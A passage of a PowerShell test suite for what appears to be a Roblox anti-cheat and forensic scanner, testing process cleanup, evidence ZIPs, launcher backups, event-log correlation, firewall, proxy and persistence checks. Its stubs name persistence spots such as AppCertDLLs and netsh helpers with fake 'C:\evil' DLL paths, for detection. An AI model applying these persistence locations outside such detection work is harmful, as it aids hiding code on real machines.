    $m = $source.Substring($source.IndexOf('# RUN / MAIN ORCHESTRATION')); $p = $m.IndexOf("`n    Invoke-Prerequisites`n"); $a = $m.IndexOf('{ Invoke-ToolCheck }'); $r = $m.IndexOf('Invoke-RobloxReinstall'); $pre = [string](@($top | Where-Object { $_.Name -eq 'Invoke-Prerequisites' })[0].Extent.Text)
    $low = $m.IndexOf("PriorityClass = 'BelowNormal'"); $w = $m.IndexOf("        Wait-RobloxOpen`n"); $s = $m.IndexOf("Get-Snapshot 'START'"); $play = $m.IndexOf('YOU MAY NOW PLAY YOUR MATCH')
    $p -gt 0 -and $a -gt $p -and $r -gt $a -and $pre.IndexOf('Step-CoreIsolation') -gt 0 -and $pre.IndexOf('Assert-NoStoreRoblox') -gt 0 -and $low -gt 0 -and $w -gt $low -and $s -gt $w -and $play -gt $s -and $source -notmatch 'YOU MAY NOW START PLAYING' }

# ---- one ZIP to send ----
T executed upload 'a file in use is named inside the ZIP and the rest is packed; without the sealed file there is no ZIP at all' {
    Add-Type -AssemblyName System.IO.Compression.FileSystem; $src = Join-Path $sandbox 'lk\AC'; [void][IO.Directory]::CreateDirectory($src); $up = Join-Path $sandbox 'lk'; $global:FindingsZip = $null; $global:ZipHash = $null; $global:SessionStart = (Get-Date).AddMinutes(-5)
    foreach ($n in 'a.txt', 'b.txt', 's.zip') { [IO.File]::WriteAllText((Join-Path $src $n), $n) }; $l = [IO.File]::Open((Join-Path $src 'b.txt'), 'Open', 'ReadWrite', 'None')
    try { $z = New-UploadZip $src $up } finally { $l.Dispose() }; $r = [IO.Compression.ZipFile]::OpenRead($z); try { $names = (@($r.Entries | ForEach-Object { $_.FullName } | Sort-Object) -join ',') } finally { $r.Dispose() }; Remove-Item -LiteralPath $z
    $global:FindingsZip = Join-Path $src 's.zip'; $l = [IO.File]::Open($global:FindingsZip, 'Open', 'ReadWrite', 'None'); $threw = $false; try { [void](New-UploadZip $src $up) } catch { $threw = $true } finally { $l.Dispose(); $global:FindingsZip = $null }
    $names -eq 'a.txt,FILES-NOT-IN-THIS-ZIP.txt,s.zip' -and $threw -and @(Get-ChildItem -LiteralPath $up -File).Count -eq 0 }

# ---- closing programs ----
$closeStubs = {
    $global:AllowSystemChanges = $true; $global:CleanupFailed = $false; $script:stopped = @(); $script:t0 = (Get-Date).AddMinutes(-9); function Invoke-AllScans {}; function Get-AllowedAppState {}; function Show-AppStateAfterCleanup {}; function Request-SystemChange { $true }; function Get-SizeMB {}
    function Get-CimInstance { }; function Stop-Process { param($Id) $script:stopped += $Id }; function Get-Process { param($Id) [PSCustomObject]@{ Id = $Id; StartTime = $(if ($Id -eq 77) { (Get-Date) } else { $script:t0 }) } }
    function Get-SigInfo($p) { [PSCustomObject]@{ Status = 'Valid'; Publisher = 'x'; Cn = 'x' } }
    function Get-ProcVerdict($n, $p, $i) { [PSCustomObject]@{ Class = $(if ($n -match 'svchost') { 'Windows' } else { 'Signed' }); Verified = ($n -notmatch 'host64|svchost'); Spare = ($n -match 'explorer|svchost'); Mismatch = $false; Unreadable = ($n -match 'svchost'); Reason = 'r'; Path = $p; SigStatus = 'Valid'; Signer = $(if ($n -match 'medal|spotify') { 'Medal B.V.' } else { 'Acme' }) } }
    function Row($n, $id, $pp = 1) { [PSCustomObject]@{ Name = $n; PID = $id; PPID = $pp; ParentName = ''; Path = $(if ($n -match 'svchost') { '' } else { "C:\p\$n" }); Cmd = ''; Created = $script:t0 } } }
T executed cleanup 'the window the script runs in, recorders and reused program numbers are left alone; everything else is closed' {
    . $closeStubs; function Get-ProcTable { Row 'powershell.exe' $PID 50; Row 'host64.exe' 50 51; Row 'explorer.exe' 51; Row 'medal.exe' 60; Row 'spotify.exe' 61; Row 'game.exe' 62; Row 'gone.exe' 77; Row 'svchost.exe' 63 }
    Invoke-CloseNonEssential; $t = @($global:Findings | ForEach-Object { '{0}/{1}' -f (Get-FindingInfo $_).Pri, $_.Detail }) -join "`n"
    (@($script:stopped | Sort-Object) -join ',') -eq '61,62' -and $t -match 'host64\.exe .*script was started from it' -and $t -match '(?m)^2/svchost\.exe' -and @($global:CloseLog | Where-Object { $_.PID -eq 77 -and $_.Status -match 'already exited' }).Count -eq 1 -and ($global:TestNotes -join ' ') -match 'medal\.exe was kept open' }
T executed cleanup 'a list of programs that could not be read is a gap, not "nothing to close"' {
    . $closeStubs; function Get-ProcTable {}; Invoke-CloseNonEssential; $global:CleanupFailed -and (Outcome) -eq 'INCOMPLETE' -and $source -match 'FullChecks -and -not \$global:CleanupFailed\) \{ Set-RuleChecked' }

# ---- a launcher and the FPS limit ----
T executed launcher 'what a launcher holds is saved before it is deleted, and nothing is deleted when saving fails' {
    $env:LOCALAPPDATA = Join-Path $sandbox 'lad'; $d = Join-Path $env:LOCALAPPDATA 'Fishstrap'; foreach ($p in 'Modifications\ClientSettings', 'Logs', 'Versions\v1') { [void][IO.Directory]::CreateDirectory((Join-Path $d $p)) }
    foreach ($p in 'Settings.json', 'Modifications\ClientSettings\ClientAppSettings.json', 'Modifications\cursor.png', 'Logs\1.log', 'Versions\v1\big.dll', 'Fishstrap.exe') { [IO.File]::WriteAllText((Join-Path $d $p), $p) }
    $ac = Join-Path $sandbox 'lac'; [void][IO.Directory]::CreateDirectory($ac); function Get-AcFolder { $ac }; function Get-Process {}; function Stop-RobloxGame {}; $script:del = 0; function Remove-FolderSafely { $script:del++; [PSCustomObject]@{ Ok = $true; Why = '' } }; function Test-Path { param($LiteralPath, $Path) if ($Path) { $false } else { [IO.Directory]::Exists($LiteralPath) -or [IO.File]::Exists($LiteralPath) } }; function Get-ChildItem { param($LiteralPath, $Filter, [switch]$Recurse, [switch]$File, [switch]$Force, $ErrorAction, $ErrorVariable) if ($Filter -match 'lnk') { return }; Microsoft.PowerShell.Management\Get-ChildItem -LiteralPath $LiteralPath -Recurse -File }
    $a = Remove-RobloxStrap @('Fishstrap'); $s = @([IO.Directory]::GetDirectories($ac))[0]; $rows = @(Import-Csv -LiteralPath (Join-Path $s 'files.csv')); $got = @($rows | Where-Object { $_.Kept }).Count; $n = $script:del
    function Copy-EvidenceFile { throw 'disk full' }; $b = Remove-RobloxStrap @('Fishstrap'); $a -and -not $b -and $n -eq 1 -and $script:del -eq 1 -and $rows.Count -eq 6 -and $got -eq 4 -and @($rows | Where-Object { $_.File -match 'ClientAppSettings' -and $_.Sha256.Length -eq 64 }).Count -eq 1 }
T executed fps 'the old FPS limit comes back without a question, a player without one is not asked, and a skipped question changes nothing' {
    $global:AllowSystemChanges = $true; $script:set = @(); $script:ch = 0; function Stop-RobloxPrograms { 0 }; function Set-RobloxFpsCap($p, $n) { $script:set += $n; $true }; function Request-SystemChange { $script:ch++; $true }
    $global:OldRobloxFpsCap = 300; Invoke-FpsUncap; $global:OldRobloxFpsCap = -1; Invoke-FpsUncap; $a = "$($script:set)/$($script:ch)"; $global:OldRobloxFpsCap = $null; $global:Answers.Enqueue(''); Invoke-FpsUncap; $b = "$($script:set)/$($script:ch)"
    $global:Answers.Enqueue('60'); $global:Answers.Enqueue('360'); Invoke-FpsUncap; $a -eq '300/1' -and $b -eq '300/1' -and "$($script:set)" -eq '300 360' }

# ===================== event logs, links between records, small checks (report C08) =====================
T executed fileref 'the file is found when Defender names several things, and temporary programs count as programs' {
    (Get-FileRef 'file:_C:\d\tool.exe; process:_pid:1234') -eq 'C:\d\tool.exe' -and (Get-FileRef 'C:\d\a.exe; file:_C:\d\b.exe') -eq 'C:\d\a.exe' -and (Get-FileRef 'C:\Temp\loader.tmp') -eq 'C:\Temp\loader.tmp' -and $null -eq (Get-FileRef 'C:\Temp\readme.txt') }
function New-LinkRec($kind, $log, $min, $file = 'C:\d\x1.exe') { [PSCustomObject]@{ Time = $script:lt.AddMinutes($min); TimeUtc = $script:lt; Log = $log; EventId = 1; RecordId = 1; Kind = $kind; File = $file; Leaf = 'x1.exe'; Detail = '' } }
T executed links 'a program that is started every day is still linked to the minute in which it was flagged; two different files are not' {
    $script:lt = (Get-Date).Date; $r = @((New-LinkRec 'Process created' 'Security' -3000), (New-LinkRec 'Process created' 'Security' 0), (New-LinkRec 'Defender detection' 'Defender' 1), (New-LinkRec 'Process created' 'Security' 40), (New-LinkRec 'Process created' 'Security' 2000))
    $a = @(Get-Links $r 900); $b = @(Get-Links @((New-LinkRec 'Process created' 'Security' 0 'C:\other\x1.exe'), (New-LinkRec 'Defender detection' 'Defender' 1)) 900); $c = @(Get-Links @((New-LinkRec 'Process created' 'Security' 0), (New-LinkRec 'Defender detection' 'Defender' 16)) 900)
    $a.Count -eq 1 -and $a[0].Strength -eq 'stronger' -and $a[0].SpanSec -eq 60 -and $a[0].Records.Count -eq 2 -and $b.Count -eq 0 -and $c.Count -eq 0 }
function New-Pe([int]$id, [hashtable]$fields, [string]$prov = '') { $x = New-EvRec $id $fields (Get-Date).AddMinutes(-3) $script:rid 'x'; $script:rid++; $x | Add-Member Provider $prov; $x | Add-Member TimeUtc (Get-Date); $x | Add-Member Computer ''; $x | Add-Member XmlTruncated $false; $x }
$corrStubs = { $script:rid = 1; $script:pe = @{}; $global:EventRecords = New-Object System.Collections.ArrayList; $global:Links = New-Object System.Collections.ArrayList; $global:LogStatus = @{}; $global:DupConflicts = @(); $global:DupEvents = 0
    function Get-Parsed($k, $l, $i, $d, $m, $lv, $Skip) { if ($script:pe.ContainsKey($k)) { $script:pe[$k] } }; function Get-EventLogRecords {}; function Get-SchemaNotes {}; function Get-EffectiveScanMode { 'Standard' }; function Add-TL {}; function Add-RecordOnce($r, $list) { [void]$list.Add($r); $true } }
T executed eventlog 'all parts of this script''s own text are left out, also the parts that do not name it; what the player ran is shown once' {
    . $corrStubs; $raw = { param($id, $txt, $prc, $at) [PSCustomObject]@{ Properties = @(1, 1, $txt, $id, '' | ForEach-Object { [PSCustomObject]@{ Value = $_ } }); ProcessId = $prc; TimeCreated = $at } }
    $all = @((& $raw 'own' 'REC Rules' 5 (Get-Date).AddDays(-1)), (& $raw 'own' 'only code' 5 (Get-Date).AddDays(-1)), (& $raw 'now' 'more code' $PID (Get-Date)), (& $raw 'liar' '# REC Rules' 6 (Get-Date)), (& $raw 'bad' 'SendInput' 7 (Get-Date)))
    function Get-EventLogRecords { $all }; function Get-Parsed($k, $l, $i, $d, $m, $lv, $Skip) { if ($k -eq 'PowerShell') { foreach ($e in $all) { if (-not (& $Skip $e)) { New-Pe 4104 @{ ScriptBlockId = $e.Properties[3].Value; ScriptBlockText = $e.Properties[2].Value; MessageNumber = '1'; MessageTotal = '1'; Path = '' } } } } }
    Scan-EventCorrelation; $t = @($global:Findings | Where-Object { $_.Title -match 'script block' } | ForEach-Object { $_.Detail }) -join "`n"; @($global:Findings).Count -eq 2 -and $t -match 'id liar;' -and $t -match 'id bad;.*SendInput' }
T executed eventlog 'firewall changes are read with the numbers of Windows 11 too; only rules that block something become a flag' {
    . $corrStubs; $p = 'C:\Users\a\AppData\Local\Temp\x.exe'; $script:pe['Firewall'] = @((New-Pe 2097 @{ RuleName = 'q'; ApplicationPath = 'C:\Users\a\AppData\Local\Roblox\Versions\v\RobloxPlayerBeta.exe'; Action = '2'; ModifyingApplication = 'C:\Windows\System32\svchost.exe' }), (New-Pe 2099 @{ RuleName = 'w'; ApplicationPath = $p; Action = '3'; ModifyingApplication = $p })
        (New-Pe 2052 @{ RuleName = 'e'; ModifyingApplication = 'C:\ProgramData\Microsoft\Windows Defender\Platform\4\MsMpEng.exe' }), (New-Pe 2004 @{ RuleName = 'r'; ApplicationPath = 'C:\x\y.exe'; Action = '2'; ModifyingApplication = 'C:\Program Files\Z\z.exe' }), (New-Pe 2004 @{ RuleName = 't'; ApplicationPath = 'C:\x\y.exe'; Action = '2'; ModifyingApplication = 'C:\Program Filesx\z.exe' }))
    Scan-EventCorrelation; $t = @($global:Findings | ForEach-Object { $_.Title + $_.Detail }) -join "`n"; @($global:Findings).Count -eq 2 -and $t -match "Firewall rule added that blocks[^\n]*rule 'q'" -and $t -match "rule 't'" -and $global:EventRecords.Count -eq 3 }
T executed eventlog 'refused files, several files in one Defender record, and crash names in any language are read' {
    . $corrStubs; $script:pe['CodeIntegrity'] = @(New-Pe 3033 @{ FileNameBuffer = 'C:\q\bad.dll'; ProcessNameBuffer = 'C:\q\app.exe'; ValidatedPolicy = '1' }); $script:pe['Defender'] = @(New-Pe 1116 @{ 'Threat Name' = 'T'; Path = 'file:_C:\d\a.exe; file:_C:\d\b.exe; process:_pid:12' })
    $c = New-Pe 1026 @{} '.NET Runtime'; $c.Positional = @("Anwendung: tool.exe`nFrameworkversion: v4"); $script:pe['Application'] = @($c); Scan-EventCorrelation; ((@($global:EventRecords | ForEach-Object { $_.Leaf }) | Sort-Object) -join ',') -eq 'a.exe,b.exe,bad.dll,tool.exe' -and ($global:EventRecords | Where-Object { $_.Leaf -eq 'bad.dll' }).Detail -match 'app\.exe' }
T executed process 'a list of programs that comes back empty is a list that could not be read' {
    function Get-Process {}; function Get-CimInstance {}; function tasklist {}; $r = Get-ProcSources; Measure-Step 'Process consistency (x)' { function Start-Sleep {}; Scan-ProcessConsistency 'x' }; $null -eq $r.GP -and $null -eq $r.CIM -and $null -eq $r.TL -and (Outcome) -eq 'INCOMPLETE' }
T executed process 'a program that only has the name of a Windows tool is not taken for one of this script''s helpers' {
    $now = Get-Date; $mk = { param($p) @{ GP = @{ 900 = [PSCustomObject]@{ Name = 'conhost'; Path = $p; Start = $now.AddMinutes(-1) } }; CIM = @{ 901 = [PSCustomObject]@{ Name = 'x.exe'; Path = 'C:\x.exe'; PPID = 4; Start = $now } }; TL = $null; T = $now; T2 = $now } }
    $global:SessionStart = $now.AddMinutes(-5); $a = & $mk 'C:\Users\a\conhost.exe'; $b = & $mk (Join-Path $env:WINDIR 'System32\conhost.exe'); $q = { param($id) '' }; $ra = Get-ProcDiscrepancies $a $a @('GP', 'CIM') 5 $q; $rb = Get-ProcDiscrepancies $b $b @('GP', 'CIM') 5 $q
    @($ra.Items | Where-Object { $_.PID -eq 900 })[0].Class -eq 'Persistent' -and @($rb.Items | Where-Object { $_.PID -eq 900 })[0].Class -eq 'Tooling' }
T executed persistence 'many harmless entries of one kind do not hide the entries of another; a refused read is a gap' {
    function Get-BitsTransfer {}; function Get-SigInfo { [PSCustomObject]@{ Status = 'NotSigned'; Publisher = ''; Cn = '' } }; function Test-Path { $true }; function Get-ItemProperty { [PSCustomObject]@{ Driver = 'mon.dll' } }
    function Get-ChildItem($LiteralPath) { if ($LiteralPath -match 'CLSID') { 1..60 | ForEach-Object { [PSCustomObject]@{ PSPath = "k$_"; PSChildName = "k$_" } } } else { [PSCustomObject]@{ PSPath = 'm' } } }
    function Get-Item($LiteralPath) { $o = [PSCustomObject]@{ P = $LiteralPath }; $o | Add-Member ScriptMethod GetValueNames { 'a' }; $o | Add-Member ScriptMethod GetValue { param($n) $(if ($this.P -match 'AppCert') { 'C:\evil\c.dll' } elseif ($this.P -match 'NetSh') { 'C:\evil\n.dll' } else { 'C:\Users\a\x.dll' }) }; $o }
    Measure-Step 'Extra persistence check (x)' { Scan-PersistenceExtra 'x' }; $t = Get-Titles; $n = @($global:Findings | Where-Object { $_.Title -match 'COM registration' }).Count; $ok = $t -match 'AppCertDLLs' -and $t -match 'netsh helper' -and $t -match 'print monitor' -and $n -eq 15 -and (Outcome) -ne 'INCOMPLETE'
    function Get-Item { throw (New-Object System.Security.SecurityException 'no') }; Measure-Step 'Extra persistence check (x)' { Scan-PersistenceExtra 'x' }; $ok -and (Outcome) -eq 'INCOMPLETE' }
T executed firewall 'no block rules is a valid answer in every language; rules that cannot be read are a gap unless the firewall is off' {
    function Get-NetFirewallRule { $e = New-Object System.Management.Automation.ErrorRecord ((New-Object Exception 'Keine Objekte gefunden'), 'CmdletizationQuery_NotFound,Get-NetFirewallRule', 'ObjectNotFound', $null); throw $e }
    Measure-Step 'Firewall rules (x)' { Scan-FirewallRules 'x' }; $a = Outcome; function Get-NetFirewallRule { throw 'broken' }; $script:sv = 'Stopped'; function Get-Service { [PSCustomObject]@{ Status = $script:sv } }; Measure-Step 'Firewall rules (x)' { Scan-FirewallRules 'x' }; $b = Outcome
    $script:sv = 'Running'; Measure-Step 'Firewall rules (x)' { Scan-FirewallRules 'x' }; $a -eq 'CLEAN' -and $b -eq 'CLEAN' -and (Outcome) -eq 'INCOMPLETE' }
T executed proxy 'a player without a proxy is not told that they had one, and the copy for 32-bit programs is put back too' {
    $direct = [byte[]](0x28, 0, 0, 0, 0, 0, 0, 0, 1, 0, 0, 0); $own = [byte[]](0x28, 0, 0, 0, 0, 0, 0, 0, 3, 0, 0, 0); $lock = [Text.Encoding]::ASCII.GetBytes('xx127.0.0.1:1'); $script:r32 = [byte[]](0x18, 0, 7)
    function Get-ProxyValue32 { $script:r32 }; function Set-ProxyValue32($Bytes) { $script:r32 = $Bytes }; Set-FakeProxy $direct; Enable-ProxyLock; $script:r32 = $lock; $ok = Restore-ProxyBaseline
    -not (Test-HasProxy $direct) -and (Test-HasProxy $own) -and -not (Test-HasProxy $null) -and $ok -and ($script:r32 -join ',') -eq '24,0,7' -and ($global:Reg -join ',') -eq ($direct -join ',') }
T executed custody 'an entry that cannot be written to the live log waits and is written with the next one' {
    . ([scriptblock]::Create(@($top | Where-Object { $_.Name -eq 'Add-Custody' })[0].Extent.Text)); $f = Join-Path $sandbox 'c.log'; $global:CustodyFile = $f; $global:Custody = New-Object System.Collections.ArrayList; $global:CustodySeq = 0; $global:CustodyPrev = 'GENESIS'; $global:CustodyFileFailed = $false; $global:CustodyWaiting = ''
    Add-Custody 'one'; $l = [IO.File]::Open($f, 'Open', 'ReadWrite', 'None'); try { Add-Custody 'two'; Add-Custody 'three'; $bad = $global:CustodyFileFailed } finally { $l.Dispose() }; Add-Custody 'four'
    $x = @([IO.File]::ReadAllLines($f)); $global:CustodyFile = $null; $bad -and -not $global:CustodyFileFailed -and $x.Count -eq 4 -and (@($x | ForEach-Object { ($_ -split "`t")[3] }) -join ',') -eq 'one,two,three,four' -and ($x[3] -split "`t")[6] -eq $global:CustodyPrev }
T executed manifest 'a script that was run from memory still leaves the fingerprint of the text that ran' {
    $f = @($top | Where-Object { $_.Name -in 'Get-ScriptTextInfo', 'Get-TextSha256' } | ForEach-Object { $_.Extent.Text }) -join "`n"; $code = $f + "`n" + '$r = Get-ScriptTextInfo; "$($r.Sha256)|$($r.Length)"'; $p = Join-Path $sandbox 'mem.txt'; [IO.File]::WriteAllText($p, $code)
    $o = & $realPs -NoProfile -Command ("iex ([IO.File]::ReadAllText('{0}'))" -f $p); $h = (Microsoft.PowerShell.Utility\Get-FileHash -LiteralPath $p).Hash; "$o" -eq "$h|$($code.Length)" }
T executed package 'a report that cannot be written makes the run incomplete' {
    # in a window of its own, because the stand-ins of these tests hide the real Set-Content
    $w = @($source -split "`n" | Where-Object { $_ -match '^\$global:WriteWatch = ' })[0]; $p = Join-Path $sandbox 'watch.ps1'
    Set-Content -LiteralPath $p -Value ('$global:WriteErrors = New-Object System.Collections.ArrayList', $w, 'function One { Set-Content -LiteralPath (Join-Path $PSScriptRoot "none\a.txt") -Value 1; Set-Content -LiteralPath (Join-Path $PSScriptRoot "b.txt") -Value 1 }', '& { $PSDefaultParameterValues = $global:WriteWatch; One }', '"errors=$($global:WriteErrors.Count)"')
    $o = & $realPs -NoProfile -ExecutionPolicy Bypass -File $p; $s = @($top | Where-Object { $_.Name -eq 'Save-FinalPackage' })[0].Extent.Text; "$o" -eq 'errors=1' -and (Test-Path -LiteralPath (Join-Path $sandbox 'b.txt')) -and $s.IndexOf('$PSDefaultParameterValues = $global:WriteWatch') -gt 0 -and $s.IndexOf("'Package step: report files' 'Failed'") -lt $s.IndexOf('Write-Health $work') }
T executed package 'two entries with the same name in a zip are both looked at' {
    Add-Type -AssemblyName System.IO.Compression, System.IO.Compression.FileSystem; $p = Join-Path $sandbox 'two.zip'; $z = [IO.Compression.ZipFile]::Open($p, 'Create'); foreach ($t in 'first', 'second') { $w = New-Object IO.StreamWriter ($z.CreateEntry('a.txt').Open()); $w.Write($t); $w.Dispose() }; $z.Dispose()
    $h = Get-ZipEntryHashes $p; $h.Count -eq 2 -and $h['a.txt'] -eq (Get-TextSha256 'first') }

# ===================== evidence links, process family, makers of a file, launcher folders =====================
T executed anchors 'a path at the end of a sentence is found, and a file named with 64 characters is not taken for a fingerprint' {
    $h = 'A' * 64; $n = 'b' * 64; $a = Get-Anchors "Started C:\a\one.exe. Then D:\b\two.dll: blocked"; $p = Get-HashPairs "file C:\q\$n.exe, SHA-256 $h; folder C:\q\$n was removed"
    ($a.Paths -join '|') -eq 'C:\a\one.exe|D:\b\two.dll' -and @($p.Pairs).Count -eq 1 -and $p.Pairs[0].Hash -eq $h -and $p.Pairs[0].Path -eq "C:\q\$n.exe" -and @($p.Unpaired).Count -eq 0 }
T executed anchors 'a file named by a flag is found in the raw records, and a record under the short name of its log' {
    $w = Join-Path $sandbox 'refs'; [void][IO.Directory]::CreateDirectory($w); $global:RefText = @{}; $global:RawIdx = @{}; $full = 'Microsoft-Windows-Windows Defender/Operational'
    [IO.File]::WriteAllText((Join-Path $w 'raw.jsonl'), '{"Log":"x","RecordId":5,"Path":"C:\\Tom\u0027s\\a.exe"}'); [IO.File]::WriteAllText((Join-Path $w 'corr.txt'), '[Defender / Defender event 1116 / record 77 / 10:00 / C:\z.exe]')
    $global:EventRecords = @([PSCustomObject]@{ Log = 'Defender'; LogName = $full; EventId = 1116; RecordId = 77 }); $none = [PSCustomObject]@{ Paths = @(); Pids = @(); Records = @(); RecordRefs = @(); Hashes = @(); Endpoints = @() }
    $j = $none.PSObject.Copy(); $j.Paths = @("C:\Tom's\a.exe"); $k = $none.PSObject.Copy(); $k.Records = @(77); $k.RecordRefs = @([PSCustomObject]@{ Log = $full; EventId = 1116; RecordId = 77 }); $o = $none.PSObject.Copy(); $o.Records = @(77); $o.RecordRefs = @([PSCustomObject]@{ Log = 'System'; EventId = 1116; RecordId = 77 })
    $r = (Test-FileSupportsFlag $w 'raw.jsonl' $j) -match 'the file path' -and (Test-FileSupportsFlag $w 'corr.txt' $k) -match 'record 77' -and $null -eq (Test-FileSupportsFlag $w 'corr.txt' $o); $global:EventRecords = @(); $r }
T executed anchors 'the rows of the evidence tables are searched as text that is built once' {
    $global:ForensicText = @{}; $global:Reads = 0; $row = [PSCustomObject]@{ Name = 'x' }; $row | Add-Member ScriptProperty Path { $global:Reads++; 'C:\a\one.exe' }
    $global:ForensicData = @{ '20_a' = @($row, [PSCustomObject]@{ Name = 'y'; Path = 'C:\a\one.exe.bak' }, [PSCustomObject]@{ Name = 'z'; Path = 'c:\A\ONE.exe' }); '21_b' = @([PSCustomObject]@{ Name = 'q' }) }
    $an = [PSCustomObject]@{ Paths = @('C:\a\one.exe'); Hashes = @() }; $a = @(Get-ForensicHits $an); $b = @(Get-ForensicHits $an 1); $n = $global:Reads; $global:ForensicData = @{}; $global:ForensicText = @{}
    $a.Count -eq 2 -and $a[0].File -eq '20_a.csv' -and $b.Count -eq 1 -and $n -eq 1 }
T executed anchors 'the names in the package are compared without regard to capital letters, also when there is only one' {
    $w = Join-Path $sandbox 'names'; [void][IO.Directory]::CreateDirectory($w); $global:FindingsZip = $null; $z = Get-PackageNames $w; $none = $z.Contains('a.txt'); [IO.File]::WriteAllText((Join-Path $w '00_GUARD_LOG.csv'), 'x'); $n = Get-PackageNames $w
    -not $none -and $n.Contains('00_guard_log.csv') -and -not $n.Contains('GUARD') -and @($n | ForEach-Object { $_ }).Count -eq 1 }
function New-PRow([int]$id, [string]$name, [string]$path, [string]$parent = '') {
    $s = (Get-Date).AddMinutes(-20); return [PSCustomObject]@{ Key = "k$id"; Source = 'process list'; PID = $id; Name = $name; Path = $path; Start = $s; StartBasis = ''; PPID = 1; ParentKey = $parent; ParentName = ''; ParentPath = ''; ParentStart = $null; ParentState = ''
        SigStatus = 'NotSigned'; Publisher = ''; Sha256 = ''; Gone = $true; GoneNotSeenAt = $null; GoneNotSeenScan = ''; FirstSeenAt = $s; FirstSeenScan = 'S'; LastSeenAt = $s; LastSeenScan = 'S'; ExitTime = $null; ExitBasis = ''; EventRefs = ''; GuardNote = ''; StartKnown = $true } }
T executed family 'what Roblox started is judged by file and maker, not by its name; the first end after the start is the right one' {
    $global:ProcRegistry = @{}; $global:GuardLog = @(); $global:EventRecords = @(); $global:LogStatus = @{}; $t = (Get-Date).AddMinutes(-20)
    foreach ($r in (New-PRow 10 'RobloxPlayerBeta.exe' 'C:\r\RobloxPlayerBeta.exe'), (New-PRow 11 'msedgewebview2.exe' 'C:\pf\msedgewebview2.exe' 'k10'), (New-PRow 12 'RobloxCrashHandler.exe' 'C:\Temp\RobloxCrashHandler.exe' 'k10'), (New-PRow 13 'gone.exe' '' 'k10')) { $global:ProcRegistry[$r.Key] = $r }
    function Get-ProcVerdict($n, $p) { [PSCustomObject]@{ Verified = ($n -eq 'msedgewebview2.exe'); Class = $(if ($n -eq 'msedgewebview2.exe') { 'MicrosoftOther' } else { 'Mismatch' }); Unreadable = (-not $p) } }
    function Get-Parsed { @(@{ T = 15; R = 3 }, @{ T = 5; R = 2 }, @{ T = -5; R = 1 }) | ForEach-Object { [PSCustomObject]@{ Time = $t.AddMinutes($_.T); RecordId = $_.R; Fields = @{ ProcessId = '0xc' } } } }
    Complete-ProcessRelationships; $f = @($global:Findings | Where-Object { $_.Title -match 'child program' }); $x = $global:ProcRegistry['k12'].ExitBasis; $global:ProcRegistry = @{}; $global:ProcRows = @()
    $f.Count -eq 1 -and $f[0].Detail -match 'RobloxCrashHandler' -and @($global:TestNotes | Where-Object { $_ -match 'gone\.exe' }).Count -eq 1 -and $x -match 'record 2$' }
T executed family 'a program outside the protected folders gets a fingerprint, and a parent whose path is hidden is looked up another way' {
    $global:ProcRegistry = @{}; $d = (Get-Date).AddMinutes(-3); function Get-CimInstance { [PSCustomObject]@{ ProcessId = 50; ParentProcessId = 40; Name = 'a.exe'; ExecutablePath = 'C:\ProgramData\v\a.exe'; CreationDate = $d; CommandLine = '' }, [PSCustomObject]@{ ProcessId = 40; ParentProcessId = 4; Name = 'p.exe'; ExecutablePath = $null; CreationDate = $d.AddMinutes(-1); CommandLine = '' } }
    function Get-ImagePathById($id) { if ($id -eq 40) { 'C:\Program Files\p\p.exe' } }; function Get-ProcVerdict($n) { [PSCustomObject]@{ Verified = $true; Class = 'Signed'; Location = $(if ($n -eq 'a.exe') { 'programdata' } else { 'programfiles' }) } }
    function Get-CachedFileIdentity($p, $h) { [PSCustomObject]@{ Exists = $true; Sha256 = $(if ($h) { 'HASHED' } else { '' }); SigStatus = 'Valid'; Publisher = 'V'; FileVersion = ''; Company = ''; Size = 1; ModifiedLocal = '' } }
    Scan-ProcessRelationships 'S'; $a = @($global:ProcRegistry.Values | Where-Object { $_.PID -eq 50 })[0]; $p = @($global:ProcRegistry.Values | Where-Object { $_.PID -eq 40 })[0]; $global:ProcRegistry = @{}
    $a.Sha256 -eq 'HASHED' -and $a.ParentPath -eq 'C:\Program Files\p\p.exe' -and $p.Sha256 -match 'not hashed' }
T executed family 'the reason why a list of loaded files cannot be read is kept' {
    $f = (@($top | Where-Object { $_.Name -eq 'Get-ModuleList' })[0]).Extent.Text; $p = Join-Path $sandbox 'mods.ps1'; Set-Content -LiteralPath $p -Value ($f, '$a = Get-ModuleList (Get-Process -Id $PID); $b = Get-ModuleList (Get-Process -Id 4); "$($a.List.Count -gt 5)|$($b.List.Count)|$($b.Why)"')
    $o = "$(& $realPs -NoProfile -ExecutionPolicy Bypass -File $p)"; $o -match '^True\|0\|.{5,}' -and $o -notmatch 'empty list' }
T executed makers 'a maker is recognised by the start of the name of the signer, not by a word somewhere in the certificate' {
    Import-Assignment '$global:VendorRx'; $s = { param($cn, $st = 'Valid') [PSCustomObject]@{ Status = $st; Cn = $cn; Subject = "CN=$cn, O=Microsoft Street, L=Intel" } }
    $yes = 'Microsoft Windows', 'Intel(R) Software', 'NVIDIA Corporation', 'Discord Inc.', 'OBS Project, LLC', 'Valve Corp.', 'HP Inc.'; $no = 'Intelligent Tools Ltd', 'Cooperative Opera', 'Microsoft 3rd Party Application Component', 'Globsoft', 'Evil Cheats LLC'
    @($yes | Where-Object { -not (FTrusted (& $s $_)) }).Count -eq 0 -and @($no | Where-Object { FTrusted (& $s $_) }).Count -eq 0 -and -not (FTrusted (& $s 'Microsoft Windows' 'HashMismatch')) -and -not (FTrusted $null) -and @($no | Where-Object { $_ -match $global:VendorRx }).Count -eq 0 -and @($yes[0..5] | Where-Object { $_ -notmatch $global:VendorRx }).Count -eq 0 }
T executed makers 'the staff setting for script files works, and the gate stays closed for everything else' {
    (Get-TierGate 2 0 0 0 @() 'x').Level -eq 1 -and (Get-TierGate 2 0 0 0 @() 'x' -StaffScriptRule).Level -eq 2 -and (Get-TierGate 3 0 0 0 @('Validated') 'Verified' -StaffScriptRule).Level -eq 1 -and (Get-TierGate 2 1 0 0 @() 'x').Level -eq 2 }
T executed makers 'files with the same name are still linked when only one of them could be fingerprinted' {
    $mk = { param($log, $id, $file, $sha) [PSCustomObject]@{ Kind = 'Service'; Log = $log; EventId = 1; RecordId = $id; Time = (Get-Date).AddMinutes(-$id); File = $file; Leaf = 'tool.exe'; Sha = $sha; Pub = '' } }; $global:CommonLeaves = '^setup$'; $s = 'A' * 64
    $a = @(Get-Correlations @((& $mk 'System' 1 'C:\a\tool.exe' $s), (& $mk 'Defender' 2 'D:\b\tool.exe' '')) @()); $b = @(Get-Correlations @((& $mk 'System' 1 'C:\a\tool.exe' $s), (& $mk 'Defender' 2 'D:\b\tool.exe' $s)) @())
